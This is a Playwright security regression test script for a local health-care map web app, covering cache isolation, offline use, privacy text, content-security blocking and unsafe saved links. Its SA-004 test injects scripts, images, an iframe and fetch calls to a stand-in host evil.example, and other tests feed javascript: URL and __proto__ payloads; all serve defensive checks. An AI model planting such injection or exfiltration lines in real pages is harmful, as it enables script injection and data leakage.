/* Security regression tests. Needs Node, Python 3 and Playwright with Chromium:
     node tools/security_test.js [folder of the app to test]
   Runs only against a local copy. Every outside request is intercepted, never sent. */
const { chromium } = require('playwright');
const http = require('http'), fs = require('fs'), path = require('path');
const root = path.resolve(process.argv[2] || path.join(__dirname, '..'));
const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.svg': 'image/svg+xml', '.png': 'image/png', '.woff2': 'font/woff2', '.webmanifest': 'application/manifest+json' };
const server = http.createServer((q, r) => {
  const p = decodeURIComponent(new URL(q.url, 'http://x').pathname);
  if (p === '/other/') { r.setHeader('Content-Type', 'text/html'); return r.end('<title>Another app on the same address</title>'); }
  const f = path.join(root, p.replace(/^\/care-map\//, '/').replace(/\/$/, '/index.html'));
  if (!p.startsWith('/care-map/') || !f.startsWith(root + path.sep) || !fs.existsSync(f)) { r.statusCode = 404; return r.end(); }
  r.setHeader('Content-Type', TYPES[path.extname(f)] || 'application/octet-stream'); fs.createReadStream(f).pipe(r);
});
const VIEWS = ['', 'sick', 'now', 'er', 'teeth', 'eyes', 'costs', 'away', 'rx', 'more', 'forms', 'words', 'cards', 'settings'];
let failed = 0, browser, B;
const jobs = [];
const test = (name, fn) => jobs.push([name, fn]);
async function run([name, fn]) {
  const c = await browser.newContext({ geolocation: { latitude: 40.7527, longitude: -73.9772 }, permissions: ['geolocation'] });
  const ext = [], errs = [];
  await c.route(u => u.hostname !== '127.0.0.1', r => { ext.push(r.request().url()); r.fulfill({ status: 204, body: '' }); });
  const p = await c.newPage();
  p.on('pageerror', e => errs.push(e.message));
  p.on('console', m => { if (/Content Security Policy/i.test(m.text())) errs.push(m.text()); });
  let bad;
  try { bad = await fn({ c, p, ext, errs }); } catch (e) { bad = e.message.split('\n')[0]; }
  if (bad) failed++;
  console.log((bad ? 'FAIL ' : 'ok   ') + name + (bad ? ': ' + bad : ''));
  await c.close();
}
const seed = async (p, s) => { await p.goto(B + '/other/'); await p.evaluate(v => localStorage.setItem('caremap.v1', v), JSON.stringify(s)); };
const swReady = async p => { await p.evaluate(() => navigator.serviceWorker.ready); await p.waitForFunction(() => navigator.serviceWorker.controller); };

(async () => {
  await new Promise(r => server.listen(0, '127.0.0.1', r));
  B = 'http://127.0.0.1:' + server.address().port; browser = await chromium.launch();

  test("SA-002 another app's cache survives, old Health Hub caches go", async ({ p }) => {
    await p.goto(B + '/other/');
    await p.evaluate(async () => { await caches.open('other-app-v1'); await caches.open('care-v1'); });
    await p.goto(B + '/care-map/'); await swReady(p); await p.waitForTimeout(500);
    const k = await p.evaluate(() => caches.keys());
    return (!k.includes('other-app-v1') && 'other app cache was deleted') || (k.includes('care-v1') && 'old cache was kept');
  });
  test('SA-007 made-up queries are not cached', async ({ p }) => {
    await p.goto(B + '/care-map/'); await swReady(p); await p.reload();
    const n = () => p.evaluate(async () => { let t = 0; for (const k of await caches.keys()) t += (await (await caches.open(k)).keys()).length; return t; });
    const a = await n();
    await p.evaluate(async () => { for (const u of ['data.js?junk=1', 'data.js?v=care-v1&x=1', 'data.js?V=care-v1', 'README.md', 'assets/%61pp.js?z=1']) await fetch(u); });
    await p.waitForTimeout(300); const b = await n();
    return b !== a && `cache grew from ${a} to ${b}`;
  });
  test('Offline still works on every screen, with the map library', async ({ p, errs }) => {
    await p.goto(B + '/care-map/'); await swReady(p); await p.reload(); await p.waitForTimeout(500);
    server.closeAllConnections(); const port = server.address().port; await new Promise(r => server.close(r));
    try {
      for (const v of VIEWS) { await p.goto('about:blank'); await p.goto(B + '/care-map/#' + v); await p.waitForTimeout(150); if (!(await p.textContent('#barTitle'))) return 'no title on #' + v; }
      await p.goto('about:blank'); await p.goto(B + '/care-map/'); await p.waitForSelector('#map .pin', { state: 'attached', timeout: 5000 });
      if (!(await p.evaluate(() => document.fonts.load('16px Figtree').then(f => f.length)))) return 'font missing';
    } finally { await new Promise(r => server.listen(port, '127.0.0.1', r)); }
    return errs.find(e => !/Failed to update a ServiceWorker/.test(e)); // expected offline: the update check can't reach the server
  });
  test('SA-003 Settings says the map service sees the area', async ({ p }) => {
    await p.goto(B + '/care-map/#settings'); const t = await p.textContent('#view-settings');
    return (/sent anywhere/.test(t) && 'still says never sent anywhere') || (!/OpenStreetMap/.test(t) && 'OpenStreetMap is not named');
  });
  test('SA-004 injected code is blocked', async ({ p, ext }) => {
    await p.goto(B + '/care-map/');
    await p.evaluate(() => {
      const s = document.createElement('script'); s.src = 'https://evil.example/x.js'; document.head.append(s);
      const t = document.createElement('script'); t.textContent = 'window.ran = 1'; document.head.append(t);
      const i = document.createElement('img'); i.setAttribute('onerror', 'window.ran = 1'); i.src = 'data:,x'; document.body.append(i);
      const g = new Image(); g.src = 'https://evil.example/leak.png'; const f = document.createElement('iframe'); f.src = 'https://evil.example/'; document.body.append(f);
      fetch('https://evil.example/leak').catch(() => {});
    });
    await p.waitForTimeout(500);
    return (ext.some(u => u.includes('evil')) && 'an outside request went out') || (await p.evaluate(() => window.ran) && 'inline code ran');
  });
  test('SA-004 normal use breaks no rule', async ({ p, errs, ext }) => {
    for (const v of VIEWS) { await p.goto('about:blank'); await p.goto(B + '/care-map/#' + v); await p.waitForTimeout(150); }
    await p.goto(B + '/care-map/#now'); await p.click('[data-mode="map"]'); await p.waitForTimeout(300);
    await p.goto('about:blank'); await p.goto(B + '/care-map/'); await p.click('#homeLocate'); await p.waitForTimeout(600);
    await p.click('.pcard h3'); await p.waitForTimeout(400); await p.click('#sheetClose'); await p.waitForTimeout(400); await p.click('#menuBtn'); await p.waitForTimeout(200);
    if (!(await p.evaluate(() => document.documentElement.style.getPropertyValue('--app-h')))) return 'sizing script did not run';
    return errs[0] || (!ext.some(u => u.startsWith('https://tile.openstreetmap.org/')) && 'no map tiles requested');
  });
  for (const h of ['constructor', '__proto__', 'toString', 'hasOwnProperty', '%63onstructor'])
    test('SA-006 #' + h + ' opens home', async ({ p, errs }) => { await p.goto(B + '/care-map/#' + h); await p.waitForTimeout(250); return errs[0] || (!(await p.isVisible('#homeCard .pcard')) && 'home is not showing'); });
  for (const h of ['constructor', '__proto__', 5, null, ['sick']])
    test('SA-006 saved category ' + JSON.stringify(h), async ({ p, errs }) => { await seed(p, { homeCat: h }); await p.goto(B + '/care-map/'); await p.waitForTimeout(250); return errs[0] || (!(await p.isVisible('#homeCard .pcard')) && 'home is not showing'); });
  for (const u of ['javascript:alert(1)', 'JaVaScRiPt:alert(1)//https://x', ' javascript:alert(1)', 'data:text/html,x', 'http://x.example/', '//x.example', { a: 1 }, 7])
    test('SA-001 unsafe saved link ' + JSON.stringify(u), async ({ p, errs }) => { await seed(p, { cards: u }); await p.goto(B + '/care-map/#cards'); return errs[0] || (!(await p.isVisible('#cardsIn')) && 'the link was shown'); });
  test('A good saved link still opens', async ({ p, errs }) => {
    const u = 'https://drive.google.com/drive/folders/FAKE'; await seed(p, { cards: u, theme: 'dark', homeCat: 'teeth' }); await p.goto(B + '/care-map/#cards');
    const s = await p.evaluate(() => JSON.parse(localStorage['caremap.v1']));
    return errs[0] || ((await p.getAttribute('#cardsBody a', 'href')) !== u && 'link lost') || ((s.theme !== 'dark' || s.homeCat !== 'teeth') && 'settings lost');
  });
  // The offline test stops the server, so it runs alone, after the rest
  const solo = jobs.filter(j => j[0].startsWith('Offline')), rest = jobs.filter(j => !solo.includes(j));
  await Promise.all([1, 2, 3].map(async () => { while (rest.length) await run(rest.shift()); }));
  for (const j of solo) await run(j);
  await browser.close(); server.closeAllConnections(); server.close();
  console.log(failed ? failed + ' failed' : 'All passed'); process.exit(failed ? 1 : 0);
})();
